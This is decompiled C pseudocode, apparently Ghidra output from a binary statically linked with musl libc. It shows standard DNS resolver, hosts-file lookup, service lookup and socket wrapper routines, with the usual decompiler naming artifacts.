  bool bVar1;
  char cVar2;
  char *pcVar3;
  ulong uVar4;
  undefined1 *puVar5;
  int iVar6;
  ulong *puVar7;
  ulong *puVar8;
  ulong local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  char *local_30 [3];
  
  puVar7 = &local_40;
  local_40 = 0;
  local_3c = 0;
  local_38 = 0;
  local_34 = 0;
  iVar6 = 0;
  puVar8 = puVar7;
  while( true ) {
    uVar4 = strtoul(__cp,local_30,0);
    pcVar3 = local_30[0];
    bVar1 = local_30[0] == __cp;
    *puVar8 = uVar4;
    if (bVar1) {
      return 0;
    }
    cVar2 = *pcVar3;
    if ((cVar2 != '\0') && (cVar2 != '.')) {
      return 0;
    }
    if (9 < (int)*__cp - 0x30U) {
      return 0;
    }
    __cp = pcVar3 + 1;
    if (cVar2 == '\0') break;
    iVar6 = iVar6 + 1;
    puVar8 = puVar8 + 1;
    if (iVar6 == 4) {
      return 0;
    }
  }
  if (iVar6 == 1) {
LAB_00046220:
    local_38 = local_3c & 0xffff;
    local_3c = local_3c >> 0x10;
  }
  else if (iVar6 != 2) {
    if (iVar6 != 0) goto LAB_00046254;
    local_3c = local_40 & 0xffffff;
    local_40 = local_40 >> 0x18;
    goto LAB_00046220;
  }
  local_34 = local_38 & 0xff;
  local_38 = local_38 >> 8;
LAB_00046254:
  iVar6 = 0;
  do {
    puVar5 = (undefined1 *)((int)&__inp->s_addr + iVar6);
    if (0xff < *puVar7) {
      return 0;
    }
    iVar6 = iVar6 + 1;
    *puVar5 = (char)*puVar7;
    puVar7 = puVar7 + 1;
  } while (iVar6 != 4);
  return 1;
}

// ---- inet_ntoa @ 00046284 ----

char * inet_ntoa(in_addr __in)

{
  undefined *puVar1;
  
  puVar1 = PTR_DAT_00090148;
  snprintf(PTR_DAT_00090148 + -0x2f88,0x10,PTR_DAT_0008ffd0 + -0x3104,__in.s_addr >> 0x18,
           __in.s_addr >> 0x10 & 0xff,__in.s_addr >> 8 & 0xff,__in.s_addr & 0xff);
  return puVar1 + -0x2f88;
}

// ---- listen @ 000462f4 ----
int listen(int __fd,int __n)

{
  int iVar1;
  
  syscall(0);
  iVar1 = __syscall_ret(0x104e,__n,0);
  return iVar1;
}

// ---- __isspace @ 00046350 ----

bool __isspace(int param_1)

{
  return param_1 == 0x20 || param_1 - 9U < 5;
}

// ---- scopeof @ 0004636c ----

byte scopeof(int *param_1)

{
  char cVar1;
  byte bVar2;
  
  cVar1 = *(char *)param_1;
  if (cVar1 != -1) {
    if ((((cVar1 != -2) || (bVar2 = 2, (*param_1 & 0xc00000) != 0x800000)) &&
        (((*param_1 != 0 ||
          ((((param_1[1] != 0 || (param_1[2] != 0)) || (*(char *)(param_1 + 3) != '\0')) ||
           ((*(char *)((int)param_1 + 0xd) != '\0' || (*(char *)((int)param_1 + 0xe) != '\0'))))))
         || (bVar2 = 2, *(char *)((int)param_1 + 0xf) != '\x01')))) &&
       ((bVar2 = 0xe, cVar1 == -2 && ((*param_1 & 0xc00000) == 0xc00000)))) {
      bVar2 = 5;
    }
    return bVar2;
  }
  return *(byte *)((int)param_1 + 1) & 0xf;
}

// ---- addrcmp @ 00046444 ----

int addrcmp(int param_1,int param_2)

{
  return *(int *)(param_2 + 0x18) - *(int *)(param_1 + 0x18);
}

// ---- name_from_dns @ 00046454 ----

int name_from_dns(undefined4 param_1,undefined4 param_2,undefined4 param_3,int param_4,
                 undefined4 param_5)

{
  undefined *puVar1;
  int iVar2;
  int *piVar3;
  byte bVar4;
  undefined1 *puVar5;
  int iVar6;
  undefined1 auStack_688 [512];
  undefined1 auStack_488 [512];
  undefined1 auStack_288 [560];
  undefined4 local_58;
  undefined4 local_54;
  int local_50;
  int local_4c [4];
  undefined1 *local_3c;
  undefined1 *local_38;
  undefined1 *local_34;
  undefined1 *local_30;
  undefined4 *local_28;
  
  local_30 = auStack_288 + 0x118;
  local_50 = 0;
  iVar6 = 0;
  local_58 = param_1;
  local_54 = param_2;
  local_3c = auStack_688;
  local_38 = auStack_488;
  local_34 = auStack_288;
  if (param_4 != 10) {
    local_4c[2] = res_mkquery(0,param_3,1,1,0,0,0,auStack_288,0x118);
    if (local_4c[2] == -1) {
      return -2;
    }
    auStack_288[3] = 0;
    iVar6 = 1;
    if (param_4 == 2) goto LAB_0004657c;
  }
  iVar2 = res_mkquery(0,param_3,1,0x1c,0,0,0,auStack_288 + iVar6 * 0x118,0x118);
  local_4c[iVar6 + 2] = iVar2;
  if (iVar2 == -1) {
    return -2;
  }
  auStack_288[iVar6 * 0x118 + 3] = 0;
  iVar6 = iVar6 + 1;
LAB_0004657c:
  piVar3 = local_4c;
  iVar2 = __res_msend_rc(iVar6,&local_34,local_4c + 2,&local_3c,piVar3,0x200,param_5);
  puVar1 = PTR_LAB_00090228;
  if (iVar2 < 0) {
    return -0xb;
  }
  iVar2 = 0;
  puVar5 = auStack_688;
  while( true ) {
    if (*piVar3 < 4) {
      return -3;
    }
    bVar4 = puVar5[3] & 0xf;
    if (bVar4 == 2) {
      return -3;
    }
    if (bVar4 == 3) {
      return 0;
    }
    iVar2 = iVar2 + 1;
    if ((puVar5[3] & 0xf) != 0) break;
    piVar3 = piVar3 + 1;
    puVar5 = puVar5 + 0x200;
    if (iVar2 == iVar6) {
      local_28 = &local_58;
      __dns_parse(auStack_688,local_4c[0],PTR_LAB_00090228 + 0x6b20);
      if (iVar2 == 2) {
        __dns_parse(auStack_488,local_4c[1],puVar1 + 0x6b20,local_28);
      }
      if (local_50 == 0) {
        return -2;
      }
      return local_50;
    }
  }
  return -4;
}

// ---- policyof @ 000466a8 ----

undefined * policyof(void *param_1)

{
  int iVar1;
  undefined *puVar2;
  undefined *__s2;
  int iVar3;
  uint __n;
  
  puVar2 = PTR_DAT_0008ffd0 + -0x30e0;
  iVar3 = 0;
  __s2 = puVar2;
  while( true ) {
    __n = (uint)(byte)__s2[0x10];
    iVar1 = memcmp(param_1,__s2,__n);
    if ((iVar1 == 0) && (puVar2[__n + iVar3 * 0x14] == (*(byte *)((int)param_1 + __n) & __s2[0x11]))
       ) break;
    iVar3 = iVar3 + 1;
    __s2 = __s2 + 0x14;
  }
  return __s2;
}

// ---- is_valid_hostname @ 00046764 ----

bool is_valid_hostname(byte *param_1)

{
  size_t sVar1;
  bool bVar3;
  int iVar2;
  
  sVar1 = strnlen((char *)param_1,0xff);
  if (sVar1 - 1 < 0xfe) {
    sVar1 = mbstowcs((wchar_t *)0x0,(char *)param_1,0);
    bVar3 = false;
    if (sVar1 != 0xffffffff) {
      while( true ) {
        if (((-1 < (char)*param_1) && (1 < *param_1 - 0x2d)) &&
           (iVar2 = isalnum((uint)*param_1), iVar2 == 0)) break;
        param_1 = param_1 + 1;
      }
      bVar3 = *param_1 == 0;
    }
  }
  else {
    bVar3 = false;
  }
  return bVar3;
}

// ---- name_from_hosts @ 00046824 ----

int name_from_hosts(int param_1,void *param_2,char *param_3,undefined4 param_4)

{
  FILE *__stream;
  uint *puVar1;
  char *pcVar2;
  int iVar3;
  char *pcVar4;
  int iVar5;
  int iVar6;
  char *pcVar7;
  int iVar8;
  undefined1 auStack_6c8 [1032];
  char local_2c0 [512];
  undefined1 auStack_c0 [144];
  size_t local_30;
  undefined *local_2c;
  
  local_30 = strlen(param_3);
  __stream = (FILE *)__fopen_rb_ca(PTR_DAT_0008ffd0 + -0x5458,auStack_c0,auStack_6c8,0x408);
  if (__stream == (FILE *)0x0) {
    iVar5 = -0xb;
    puVar1 = (uint *)__errno_location();
    if ((*puVar1 < 0x15) && ((0x102004U >> (*puVar1 & 0x1f) & 1) != 0)) {
      iVar5 = 0;
    }
    return iVar5;
  }
  local_2c = PTR_LAB_00090228;
  iVar5 = 0;
  iVar8 = 0;
  iVar6 = 0;
LAB_00046ab4:
  do {
    do {
      do {
        pcVar4 = fgets_unlocked(local_2c0,0x200,__stream);
        if ((pcVar4 == (char *)0x0) || (iVar6 == 0x30)) {
          __fclose_ca(__stream);
          if (iVar6 != 0) {
            return iVar6;
          }
          return iVar8;
        }
        pcVar4 = strchr(local_2c0,0x23);
        if (pcVar4 != (char *)0x0) {
          *pcVar4 = '\n';
          pcVar4[1] = '\0';
        }
        pcVar4 = local_2c0 + 1;
        do {
          do {
            pcVar2 = strstr(pcVar4,param_3);
            if (pcVar2 == (char *)0x0) goto LAB_00046ab4;
            iVar3 = __isspace((int)pcVar2[-1]);
            pcVar4 = pcVar2 + 1;
          } while (iVar3 == 0);
          iVar3 = __isspace((int)pcVar2[local_30]);
          pcVar4 = pcVar2 + 1;
          pcVar2 = local_2c0;
        } while (iVar3 == 0);
        do {
          pcVar4 = pcVar2;
          pcVar2 = pcVar4 + 1;
          if (*pcVar4 == '\0') break;
          iVar3 = __isspace();
        } while (iVar3 == 0);
        *pcVar4 = '\0';
        iVar3 = __lookup_ipliteral(param_1 + iVar6 * 0x1c,local_2c0,param_4);
      } while (iVar3 == 0);
      if (iVar3 == 1) {
        iVar6 = iVar6 + 1;
      }
      else {
        iVar8 = -2;
      }
    } while (iVar5 != 0);
    while ((pcVar4 = pcVar2, *pcVar2 != '\0' && (iVar5 = __isspace(), iVar5 != 0))) {
      pcVar2 = pcVar2 + 1;
    }
    do {
      pcVar7 = pcVar4;
      if (*pcVar7 == '\0') break;
      iVar5 = __isspace();
      pcVar4 = pcVar7 + 1;
    } while (iVar5 == 0);
    *pcVar7 = '\0';
    iVar5 = is_valid_hostname(pcVar2);
    if (iVar5 != 0) {
      memcpy(param_2,pcVar2,(size_t)(pcVar7 + (1 - (int)pcVar2)));
      iVar5 = 1;
    }
  } while( true );
}

// ---- dns_parse_callback @ 00046b20 ----

undefined4 dns_parse_callback(int *param_1,int param_2,void *param_3,int param_4,int param_5)

{
  int iVar1;
  undefined4 *puVar2;
  char acStack_110 [260];
  
  iVar1 = param_1[2];
  if (0x2f < iVar1) {
    return 0xffffffff;
  }
  if (param_2 == 5) {
    iVar1 = dn_expand(param_5,param_5 + 0x200,param_3,acStack_110,0x100);
    if ((iVar1 < 1) || (iVar1 = is_valid_hostname(acStack_110), iVar1 == 0)) {
      return 0;
    }
    strcpy((char *)param_1[1],acStack_110);
  }
  else {
    if (param_2 != 0x1c) {
      if (param_2 != 1) {
        return 0;
      }
      if (param_4 == 4) {
        puVar2 = (undefined4 *)(*param_1 + iVar1 * 0x1c);
        *puVar2 = 2;
        puVar2[1] = 0;
        param_1[2] = iVar1 + 1;
        memcpy(puVar2 + 2,param_3,4);
        return 0;
      }
      return 0xffffffff;
    }
    if (param_4 != 0x10) {
      return 0xffffffff;
    }
    puVar2 = (undefined4 *)(*param_1 + iVar1 * 0x1c);
    *puVar2 = 10;
    puVar2[1] = 0;
    param_1[2] = iVar1 + 1;
    memcpy(puVar2 + 2,param_3,0x10);
  }
  return 0;
}

// ---- __lookup_name @ 00046c94 ----
size_t __lookup_name(int *param_1,undefined1 *param_2,char *param_3,int param_4,uint param_5)

{
  char cVar1;
  code *pcVar2;
  size_t sVar3;
  int *piVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  char *pcVar8;
  sockaddr *psVar9;
  sockaddr *__src;
  uint uVar10;
  size_t sVar11;
  size_t sVar12;
  socklen_t __len;
  undefined *puVar13;
  size_t __nmemb;
  int iVar14;
  uint uVar15;
  sockaddr local_1d8;
  undefined4 local_1c8;
  undefined4 local_1c4;
  int local_1c0;
  undefined1 local_d8 [12];
  char local_cc [8];
  undefined4 local_c4;
  undefined4 local_c0;
  uint local_7c;
  sockaddr local_74;
  sockaddr local_64;
  socklen_t local_54;
  int local_50 [2];
  sockaddr *local_48;
  int local_44;
  code *local_40;
  code *local_3c;
  uint local_38;
  uint local_34;
  undefined4 local_30;
  
  *param_2 = 0;
  if (param_3 != (char *)0x0) {
    sVar3 = strnlen(param_3,0xff);
    if (0xfd < sVar3 - 1) {
      return 0xfffffffe;
    }
    memcpy(param_2,param_3,sVar3 + 1);
  }
  if ((param_5 & 8) != 0) {
    if (param_4 == 10) {
      param_4 = 0;
    }
    else {
      param_5 = param_5 - 8;
    }
  }
  if (param_3 != (char *)0x0) {
    sVar3 = __lookup_ipliteral(param_1,param_3,param_4);
    if (sVar3 == 0) {
      if ((param_5 & 4) != 0) {
        return 0xfffffffe;
      }
      sVar3 = name_from_hosts(param_1,param_2,param_3,param_4);
      if (sVar3 == 0) {
        psVar9 = &local_1d8;
        iVar14 = __get_resolv_conf(local_d8,psVar9,0x100);
        uVar15 = 0;
        uVar7 = 0;
        if (iVar14 < 0) {
          return 0xffffffff;
        }
        while( true ) {
          pcVar8 = param_3 + uVar7;
          cVar1 = *pcVar8;
          uVar10 = uVar7 - 1;
          if (cVar1 == '\0') break;
          if (cVar1 == '.') {
            uVar15 = uVar15 + 1;
          }
          uVar7 = uVar7 + 1;
        }
        if (((uVar15 < local_7c) && (param_3[uVar10] != '.')) ||
           (local_1d8._0_4_ = local_1d8._0_4_ & 0xffffff, param_3[uVar10] != '.')) {
          if (uVar7 == 0) {
            return 0xfffffffe;
          }
        }
        else {
          if (uVar10 == 0) {
            return 0xfffffffe;
          }
          uVar7 = uVar10;
          if (pcVar8[-2] == '.') {
            return 0xfffffffe;
          }
        }
        if (0xff < uVar7) {
          return 0xfffffffe;
        }
        memcpy(param_2,param_3,uVar7);
        puVar13 = PTR_LAB_00090228;
        local_40 = (code *)(param_2 + uVar7);
        param_2[uVar7] = 0x2e;
        local_48 = (sockaddr *)(puVar13 + 0x6350);
        local_44 = uVar7 + 1;
        local_3c = (code *)(PTR_LAB_00090228 + 0x6454);
        do {
          do {
            __src = psVar9;
            if (*(char *)&psVar9->sa_family == '\0') {
LAB_00047028:
              *local_40 = (code)0x0;
              sVar3 = name_from_dns(param_1,param_2,param_3,param_4,local_d8);
              if ((int)sVar3 < 1) {
                if (sVar3 == 0) {
                  return 0xfffffffe;
                }
                return sVar3;
              }
              goto LAB_00046db0;
            }
            while (iVar14 = (*(code *)local_48)((int)*(char *)&__src->sa_family), psVar9 = __src,
                  iVar14 != 0) {
              __src = (sockaddr *)((int)&__src->sa_family + 1);
            }
            while ((*(char *)&psVar9->sa_family != '\0' &&
                   (iVar14 = (*(code *)local_48)(), iVar14 == 0))) {
              psVar9 = (sockaddr *)((int)&psVar9->sa_family + 1);
            }
            if (__src == psVar9) goto LAB_00047028;
            uVar15 = (int)psVar9 - (int)__src;
          } while (0xff - uVar7 <= uVar15);
          memcpy(param_2 + local_44,__src,uVar15);
          pcVar2 = local_3c;
          param_2[local_44 + uVar15] = 0;
          sVar3 = (*pcVar2)(param_1,param_2,param_2,param_4,local_d8);
        } while (sVar3 == 0);
      }
    }
    if ((int)sVar3 < 1) {
      return sVar3;
    }
    goto LAB_00046db0;
  }
  uVar7 = param_5 & 1;
  if (uVar7 == 0) {
    iVar14 = 0;
    if (param_4 != 10) {
      param_1[1] = 0;
      param_1[3] = 0;
      param_1[4] = 0;
      param_1[5] = 0;
      param_1[6] = 0;
      *param_1 = 2;
      param_1[2] = 0x7f000001;
      if (param_4 == 2) goto LAB_00047170;
      iVar14 = 1;
    }
    piVar4 = param_1 + iVar14 * 7;
    sVar3 = iVar14 + 1;
    *piVar4 = 10;
    piVar4[5] = 0;
    piVar4[1] = 0;
    piVar4[2] = 0;
    piVar4[3] = 0;
    piVar4[4] = 0;
    piVar4[6] = 0;
    *(undefined1 *)((int)piVar4 + 0x17) = 1;
  }
  else {
    if (param_4 == 10) {
      uVar7 = 0;
    }
    else {
      param_1[1] = 0;
      param_1[2] = 0;
      param_1[3] = 0;
      param_1[4] = 0;
      param_1[5] = 0;
      param_1[6] = 0;
      *param_1 = 2;
      if (param_4 == 2) {
LAB_00047170:
        sVar3 = 1;
        goto LAB_00046db0;
      }
    }
    piVar4 = param_1 + uVar7 * 7;
    sVar3 = uVar7 + 1;
    piVar4[1] = 0;
    piVar4[2] = 0;
    piVar4[3] = 0;
    piVar4[4] = 0;
    piVar4[5] = 0;
    piVar4[6] = 0;
    *piVar4 = 10;
  }
LAB_00046db0:
  __nmemb = sVar3;
  if ((param_5 & 8) != 0) {
    if ((param_5 & 0x10) == 0) {
      piVar4 = param_1;
      sVar12 = 0;
      do {
        sVar11 = sVar12 + 1;
        if (*piVar4 == 10) {
          if ((int)sVar12 < (int)sVar3) {
            piVar4 = param_1 + sVar12 * 7;
            __nmemb = 0;
            do {
              if (*piVar4 == 10) {
                memcpy(param_1 + __nmemb * 7,piVar4,0x1c);
                __nmemb = __nmemb + 1;
              }
              sVar12 = sVar12 + 1;
              piVar4 = piVar4 + 7;
            } while (sVar12 != sVar3);
          }
          break;
        }
        piVar4 = piVar4 + 7;
        sVar12 = sVar11;
      } while ((int)sVar11 < (int)sVar3);
    }
    piVar4 = param_1 + 5;
    puVar13 = PTR_DAT_0008ffd0 + -0x30f0;
    for (sVar3 = 0; __nmemb != sVar3; sVar3 = sVar3 + 1) {
      if (piVar4[-5] == 2) {
        memcpy(piVar4,piVar4 + -3,4);
        memcpy(piVar4 + -3,puVar13,0xc);
        piVar4[-5] = 10;
      }
      piVar4 = piVar4 + 7;
    }
  }
  if ((1 < (int)__nmemb) && (sVar3 = 0, piVar4 = param_1, param_4 != 2)) {
    do {
      if (*piVar4 != 2) {
        if (__nmemb == sVar3) {
          return __nmemb;
        }
        pthread_setcancelstate(1,local_50);
        local_30._0_2_ = 10;
        local_30._2_1_ = -1;
        local_30._3_1_ = -1;
        local_40 = (code *)(PTR_LAB_00090228 + 0x66a8);
        piVar4 = param_1 + 2;
        local_3c = (code *)(PTR_LAB_00090228 + 0x636c);
        sVar3 = 0;
        puVar13 = PTR_DAT_0008ffd0 + -0x30f0;
        do {
          iVar14 = piVar4[-2];
          local_1d8.sa_family = local_30._0_2_;
          local_1d8.sa_data[0] = local_30._2_1_;
          local_1d8.sa_data[1] = (char)local_30;
          local_1c0 = piVar4[-1];
          local_74.sa_family = 2;
          local_74.sa_data[0] = -1;
          local_74.sa_data[1] = -1;
          local_d8._0_2_ = 0;
          local_d8[2] = '\0';
          local_d8[3] = '\0';
          local_d8[4] = '\0';
          local_d8[5] = '\0';
          local_d8[6] = '\0';
          local_d8[7] = '\0';
          local_d8[8] = '\0';
          local_d8[9] = '\0';
          local_d8[10] = '\0';
          local_d8[0xb] = '\0';
          local_cc[0] = '\0';
          local_cc[1] = '\0';
          local_cc[2] = '\0';
          local_cc[3] = '\0';
          local_cc[4] = '\0';
          local_cc[5] = '\0';
          local_cc[6] = '\0';
          local_cc[7] = '\0';
          local_c4 = 0;
          local_c0 = 0;
          local_1d8.sa_data[2] = '\0';
          local_1d8.sa_data[3] = '\0';
          local_1d8.sa_data[4] = '\0';
          local_1d8.sa_data[5] = '\0';
          local_1d8.sa_data[6] = '\0';
          local_1d8.sa_data[7] = '\0';
          local_1d8.sa_data[8] = '\0';
          local_1d8.sa_data[9] = '\0';
          local_1d8.sa_data[10] = '\0';
          local_1d8.sa_data[0xb] = '\0';
          local_1d8.sa_data[0xc] = '\0';
          local_1d8.sa_data[0xd] = '\0';
          local_1c8 = 0;
          local_1c4 = 0;
          local_64.sa_family = 0;
          local_64.sa_data[0] = '\0';
          local_64.sa_data[1] = '\0';
          local_64.sa_data[2] = '\0';
          local_64.sa_data[3] = '\0';
          local_64.sa_data[4] = '\0';
          local_64.sa_data[5] = '\0';
          local_64.sa_data[6] = '\0';
          local_64.sa_data[7] = '\0';
          local_64.sa_data[8] = '\0';
          local_64.sa_data[9] = '\0';
          local_64.sa_data[10] = '\0';
          local_64.sa_data[0xb] = '\0';
          local_64.sa_data[0xc] = '\0';
          local_64.sa_data[0xd] = '\0';
          local_74.sa_data[2] = '\0';
          local_74.sa_data[3] = '\0';
          local_74.sa_data[4] = '\0';
          local_74.sa_data[5] = '\0';
          local_74.sa_data[6] = '\0';
          local_74.sa_data[7] = '\0';
          local_74.sa_data[8] = '\0';
          local_74.sa_data[9] = '\0';
          local_74.sa_data[10] = '\0';
          local_74.sa_data[0xb] = '\0';
          local_74.sa_data[0xc] = '\0';
          local_74.sa_data[0xd] = '\0';
          pcVar8 = local_1d8.sa_data + 6;
          if (iVar14 == 10) {
            memcpy(pcVar8,piVar4,0x10);
            local_48 = &local_1d8;
            __len = 0x1c;
            psVar9 = (sockaddr *)local_d8;
          }
          else {
            memcpy(local_d8 + 8,puVar13,0xc);
            memcpy(&local_1c4,piVar4,4);
            memcpy(pcVar8,puVar13,0xc);
            memcpy(&local_1c4,piVar4,4);
            memcpy(local_74.sa_data + 2,piVar4,4);
            local_48 = &local_74;
            __len = 0x10;
            psVar9 = &local_64;
          }
          local_54 = __len;
          iVar5 = (*local_40)(pcVar8);
          local_44 = (*local_3c)(pcVar8);
          local_38 = (uint)*(byte *)(iVar5 + 0x13);
          local_34 = (uint)*(byte *)(iVar5 + 0x12);
          iVar5 = socket(iVar14,0x80001,0x11);
          if (iVar5 < 0) {
            uVar7 = 0;
            uVar15 = 0;
          }
          else {
            iVar6 = connect(iVar5,local_48,__len);
            if (iVar6 == 0) {
              iVar6 = getsockname(iVar5,psVar9,&local_54);
              uVar15 = 0x40000000;
              uVar7 = 0;
              if (iVar6 == 0) {
                if (iVar14 == 2) {
                  memcpy(&local_c4,local_64.sa_data + 2,4);
                }
                local_48 = (sockaddr *)(local_d8 + 8);
                iVar14 = (*local_3c)();
                uVar15 = 0x40000000;
                if (iVar14 == local_44) {
                  uVar15 = 0x60000000;
                }
                iVar14 = (*local_40)(local_48);
                if (*(byte *)(iVar14 + 0x13) == local_38) {
                  uVar15 = uVar15 | 0x10000000;
                }
                uVar7 = 0;
                uVar10 = 0;
                do {
                  if (((uint)(byte)(local_d8[uVar10 + 8] ^ local_1d8.sa_data[uVar10 + 6]) &
                      0x80 >> (uVar7 & 7)) != 0) break;
                  uVar7 = uVar7 + 1;
                  uVar10 = uVar7 >> 3;
                } while (uVar7 != 0x80);
              }
            }
            else {
              uVar7 = 0;
              uVar15 = 0;
            }
            close(iVar5);
          }
          uVar10 = 0x30 - sVar3;
          sVar3 = sVar3 + 1;
          piVar4[4] = uVar7 << 8 | (0xf - local_44) * 0x10000 | uVar10 | local_34 << 0x14 | uVar15;
          piVar4 = piVar4 + 7;
          if (__nmemb == sVar3) {
            qsort(param_1,__nmemb,0x1c,(__compar_fn_t)(PTR_LAB_00090228 + 0x6444));
            pthread_setcancelstate(local_50[0],(int *)0x0);
            return __nmemb;
          }
        } while( true );
      }
      sVar3 = sVar3 + 1;
      piVar4 = piVar4 + 7;
    } while (__nmemb != sVar3);
  }
  return __nmemb;
}

// ---- __lookup_serv @ 000475bc ----

int __lookup_serv(undefined2 *param_1,char *param_2,int param_3,int param_4,uint param_5)

{
  uint uVar1;
  ulong uVar2;
  FILE *__stream;
  uint *puVar3;
  byte *pbVar4;
  char *pcVar5;
  int iVar6;
  byte *__haystack;
  byte *__nptr;
  int iVar7;
  undefined1 auStack_558 [1032];
  undefined1 auStack_150 [144];
  byte local_c0 [128];
  byte *local_40 [2];
  size_t local_38;
  uint local_34;
  char *local_30;
  undefined *local_2c;
  
  local_40[0] = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2648;
  if (param_4 == 1) {
    iVar7 = 0x11;
    if (param_3 == 0) {
      param_3 = 0x11;
      goto LAB_0004762c;
    }
LAB_000476d8:
    if (param_3 == iVar7) goto LAB_0004762c;
LAB_000476e0:
    iVar7 = -8;
  }
  else {
    if (param_4 == 2) {
      iVar7 = 6;
      if (param_3 != 0) goto LAB_000476d8;
      param_3 = 6;
    }
    else if (param_4 != 0) {
      if (param_2 != (char *)0x0) {
        return -8;
      }
      *param_1 = 0;
      *(char *)(param_1 + 1) = (char)param_3;
      *(char *)((int)param_1 + 3) = (char)param_4;
      return 1;
    }
LAB_0004762c:
    uVar2 = 0;
    if (param_2 != (char *)0x0) {
      if (*param_2 == '\0') goto LAB_000476e0;
      uVar2 = strtoul(param_2,(char **)local_40,10);
      if (*local_40[0] != 0) {
        if ((param_5 & 0x400) != 0) {
          return -2;
        }
        local_38 = strlen(param_2);
        __stream = (FILE *)__fopen_rb_ca(PTR_DAT_0008ffd0 + -0x3068,auStack_150,auStack_558,0x408);
        if (__stream == (FILE *)0x0) {
          puVar3 = (uint *)__errno_location();
          if (0x14 < *puVar3) {
            return -0xb;
          }
          if ((0x102004U >> (*puVar3 & 0x1f) & 1) == 0) {
            return -0xb;
          }
          return -8;
        }
        local_30 = PTR_DAT_0008ffd0 + -0x3058;
        local_2c = PTR_DAT_0008ffd0;
        iVar7 = 0;
LAB_000477b4:
        do {
          uVar1 = (uint)(iVar7 < 2);
LAB_00047848:
          do {
            do {
              local_34 = uVar1;
              pcVar5 = fgets_unlocked((char *)local_c0,0x80,__stream);
              if ((pcVar5 == (char *)0x0) || (local_34 == 0)) {
                __fclose_ca(__stream);
                if (iVar7 != 0) {
                  return iVar7;
                }
                return -8;
              }
              pcVar5 = strchr((char *)local_c0,0x23);
              __haystack = local_c0;
              if (pcVar5 != (char *)0x0) {
                *pcVar5 = '\n';
                pcVar5[1] = '\0';
              }
              do {
                pbVar4 = (byte *)strstr((char *)__haystack,param_2);
                uVar1 = local_34;
                if (pbVar4 == (byte *)0x0) goto LAB_00047848;
              } while ((((local_c0 < pbVar4) && ((char)pbVar4[-1] != 0x20)) &&
                       (__haystack = pbVar4 + 1, 4 < (int)(char)pbVar4[-1] - 9U)) ||
                      ((__nptr = local_c0, (pbVar4[local_38] & 0xdf) != 0 &&
                       (__haystack = pbVar4 + 1, 4 < (int)(char)pbVar4[local_38] - 9U))));
              for (; ((*__nptr & 0xdf) != 0 && (4 < (int)(char)*__nptr - 9U)); __nptr = __nptr + 1)
              {
              }
              uVar2 = strtoul((char *)__nptr,(char **)local_40,10);
              uVar1 = (uint)(iVar7 < 2);
            } while ((0xffff < uVar2) || (local_40[0] == __nptr));
            iVar6 = strncmp((char *)local_40[0],local_30,4);
            if (iVar6 == 0) {
              if (param_3 == 6) goto LAB_000477b4;
              iVar6 = iVar7 * 2;
              param_1[iVar6] = (short)uVar2;
              iVar7 = iVar7 + 1;
              (param_1 + iVar6)[1] = 0x1101;
            }
            iVar6 = strncmp((char *)local_40[0],local_2c + -0x3050,4);
            uVar1 = (uint)(iVar7 < 2);
          } while (iVar6 != 0);
          if (param_3 != 0x11) {
            iVar6 = iVar7 * 2;
            param_1[iVar6] = (short)uVar2;
            iVar7 = iVar7 + 1;
            (param_1 + iVar6)[1] = 0x602;
          }
        } while( true );
      }
      if (0xffff < uVar2) {
        return -8;
      }
    }
    if (param_3 == 0x11) {
      iVar6 = 0;
    }
    else {
      param_1[1] = 0x602;
      *param_1 = (short)uVar2;
      iVar6 = 1;
      if (param_3 == 6) {
        return 1;
      }
    }
    param_1[iVar6 * 2] = (short)uVar2;
    iVar7 = iVar6 + 1;
    (param_1 + iVar6 * 2)[1] = 0x1101;
  }
  return iVar7;
}

// ---- ntohs @ 000479f0 ----

uint16_t ntohs(uint16_t __netshort)

{
  return __netshort;
}

// ---- recv @ 000479f8 ----

ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = recvfrom(__fd,__buf,__n,__flags,(sockaddr *)0x0,(socklen_t *)0x0);
  return sVar1;
}

// ---- recvfrom @ 00047a34 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  undefined4 uVar1;
  ssize_t sVar2;
  
  uVar1 = __syscall_cp(0x1050,__fd,__buf,__n,__flags,__addr,__addr_len);
  sVar2 = __syscall_ret(uVar1);
  return sVar2;
}

// ---- res_mkquery @ 00047a90 ----

size_t res_mkquery(uint param_1,char *param_2,uint param_3,uint param_4)

{
  char cVar1;
  size_t __n;
  int iVar2;
  int iVar3;
  size_t __n_00;
  void *in_stack_0000001c;
  int in_stack_00000020;
  char cStack_151;
  undefined2 local_150;
  char local_14e;
  undefined1 local_14d [10];
  char local_143 [267];
  undefined1 auStack_38 [20];
  
  __n = strnlen(param_2,0xff);
  if ((__n != 0) && (param_2[__n - 1] == '.')) {
    __n = __n - 1;
  }
  __n_00 = (uint)(__n != 0) + __n + 0x11;
  if ((((__n < 0xfe) && ((int)__n_00 <= in_stack_00000020)) && (param_1 < 0x10)) &&
     ((param_3 | param_4) < 0x100)) {
    memset(&local_150,0,__n_00);
    local_14d[0] = 0x20;
    local_14e = (char)param_1 * '\b' + '\x01';
    local_14d[2] = 1;
    memcpy(local_143,param_2,__n);
    iVar2 = 0xd;
    while (iVar3 = iVar2, *(char *)((int)&local_150 + iVar2) != '\0') {
      while( true ) {
        cVar1 = *(char *)((int)&local_150 + iVar3);
        if ((cVar1 == '\0') || (cVar1 == '.')) break;
        iVar3 = iVar3 + 1;
      }
      if (0x3e < (iVar3 - iVar2) - 1U) goto LAB_00047b28;
      (&cStack_151)[iVar2] = (char)(iVar3 - iVar2);
      iVar2 = iVar3 + 1;
    }
    *(char *)((int)&local_150 + iVar2 + 1) = (char)param_4;
    local_14d[iVar2] = (char)param_3;
    __clock_gettime64(0,auStack_38);
    local_150 = SUB42(auStack_38._12_4_,2) + (short)auStack_38._12_4_;
    memcpy(in_stack_0000001c,&local_150,__n_00);
  }
  else {
LAB_00047b28:
    __n_00 = 0xffffffff;
  }
  return __n_00;
}

// ---- mtime @ 00047c74 ----
int mtime(void)

{
  undefined1 auStack_18 [4];
  int local_14;
  int local_c;
  
  __clock_gettime64(0,auStack_18);
  return local_14 * 1000 + local_c / 1000000;
}

// ---- cleanup @ 00047ce0 ----

void cleanup(EVP_PKEY_CTX *ctx)

{
  syscall(0);
  return;
}

// ---- __res_msend_rc @ 00047cf0 ----

undefined4
__res_msend_rc(int param_1,int param_2,int param_3,int param_4,void *param_5,size_t param_6,
              int param_7)

{
